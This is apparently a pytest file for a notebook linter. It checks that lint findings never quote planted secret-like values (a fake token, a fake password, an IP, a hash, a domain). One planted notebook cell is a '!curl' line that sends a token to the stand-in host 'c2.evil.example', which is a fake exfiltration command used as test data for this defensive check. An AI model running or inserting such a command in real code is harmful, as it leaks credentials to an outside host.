"""AN-070: no finding quotes a value of the content. Secret-like values and indicators are
planted everywhere a check reads (literals of the SDK calls, assignments, magics, syntax
errors, metadata) and no part of any finding may contain one. The values are fake."""

import json

import pytest
from knots.lint import Finding, lint_notebook_bytes, lint_script_bytes

CREDENTIAL_LIKE = "fake-token-0123456789"
NAME_LIKE = "fake_token_0123456789"
"""A value that is a valid request name: the old message quoted it, the new one never."""
PHRASE_LIKE = "hunter2-not-a-real-password"
IP = "203.0.113.47"
DOMAIN = "c2.evil.example"
SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
DATASET_LIKE = "bronze.fake-token-0123456789"
"""A value that is a valid dataset name: quoted by the old message, never by the new."""
VALUES = (CREDENTIAL_LIKE, NAME_LIKE, PHRASE_LIKE, IP, DOMAIN, SHA256, DATASET_LIKE)

CELLS = (
    f'password = "{PHRASE_LIKE}"\nhost = "{IP}"\n',
    f"%env CREDENTIAL_LIKE={CREDENTIAL_LIKE}\n",
    f"!curl https://{DOMAIN}/?t={CREDENTIAL_LIKE}\n",
    f'def broken(:\n    "{SHA256}"\n',
    "import knots\n"
    f'knots.fetch("{NAME_LIKE}")\n'
    f'knots.fetch("{IP}")\n'
    f'knots.fetch("{DOMAIN}" + "{CREDENTIAL_LIKE}")\n'
    f'knots.read("{DATASET_LIKE}")\n'
    f'knots.read("{DOMAIN}")\n'
    f'knots.emit("{DATASET_LIKE}", {{"ip": "{IP}"}})\n'
    f'knots.emit("{SHA256}", {{}})\n'
    f'ctx.request("{NAME_LIKE}", token="{CREDENTIAL_LIKE}")\n',
    "import socket\n",
)


def notebook(knots: dict[str, object]) -> bytes:
    return json.dumps(
        {
            "cells": [
                {"cell_type": "code", "source": s, "metadata": {}, "outputs": []} for s in CELLS
            ],
            "metadata": {"knots": knots},
            "nbformat": 4,
            "nbformat_minor": 5,
        }
    ).encode()


GOOD_META: dict[str, object] = {
    "kind": "act",
    "capability": "detection",
    "source": "defender-endpoint",
    "action": "endpoint.isolate",
    "requests": {"action": {}},
    "inputs": [{"dataset": "bronze.defender-endpoint"}],
    "outputs": ["silver.signals"],
    "description": f"{PHRASE_LIKE} {IP}",
}
METAS: tuple[dict[str, object], ...] = (
    GOOD_META,
    {**GOOD_META, "capability": CREDENTIAL_LIKE},
    {**GOOD_META, "source": DOMAIN},
    {**GOOD_META, "inputs": [{"dataset": IP}]},
    {**GOOD_META, "outputs": [SHA256]},
    {**GOOD_META, "requests": {CREDENTIAL_LIKE: {}}},
    {**GOOD_META, "queryKinds": [PHRASE_LIKE]},
    {**GOOD_META, "decisionPoint": DOMAIN},
    {**GOOD_META, "maxClassification": CREDENTIAL_LIKE},
    {**GOOD_META, "kind": CREDENTIAL_LIKE},
    {"name": f"{PHRASE_LIKE}", "stage": "ingest", "sourceId": CREDENTIAL_LIKE, "description": IP},
)


def parts(finding: Finding) -> list[str]:
    return [
        finding.rule_id,
        finding.title,
        finding.location.key(),
        finding.message,
        finding.fix,
        finding.example,
        json.dumps(finding.to_json()),
    ]


def assert_no_value(findings: list[Finding]) -> None:
    assert findings
    for finding in findings:
        for text in parts(finding):
            for value in VALUES:
                assert value not in text, (finding.rule_id, finding.message)


@pytest.mark.parametrize("meta", METAS, ids=range(len(METAS)))
def test_no_notebook_finding_quotes_a_value(meta: dict[str, object]) -> None:
    for stem in (
        None,
        "act-defender-endpoint-endpoint-isolate",
        CREDENTIAL_LIKE,
        f"silver-{CREDENTIAL_LIKE}",
    ):
        assert_no_value(lint_notebook_bytes(notebook(meta), stem))


def test_the_old_messages_did_quote_some_of_them() -> None:
    """Why the new message lists the declared names instead: the old one named a literal
    that looked like a request name, and ``lint()`` keeps that text word for word."""
    findings = lint_notebook_bytes(notebook(GOOD_META), "act-defender-endpoint-endpoint-isolate")
    legacy = " ".join(str(f.legacy) for f in findings if f.legacy is not None)
    assert NAME_LIKE in legacy
    assert_no_value(findings)


def test_no_script_finding_quotes_a_value() -> None:
    for cell in CELLS:
        script = f"from knots.connector import ActionContext\n{cell}"
        findings = lint_script_bytes(script.encode())
        if findings:
            assert_no_value(findings)
    assert_no_value(lint_script_bytes("\n".join(CELLS).encode()))
    assert_no_value(lint_script_bytes(f"{CREDENTIAL_LIKE}\xff".encode("latin-1")))


def test_an_unreadable_notebook_quotes_nothing() -> None:
    assert_no_value(lint_notebook_bytes(f"{CREDENTIAL_LIKE} {IP}".encode()))
    assert_no_value(lint_notebook_bytes(json.dumps({"nbformat": CREDENTIAL_LIKE}).encode()))
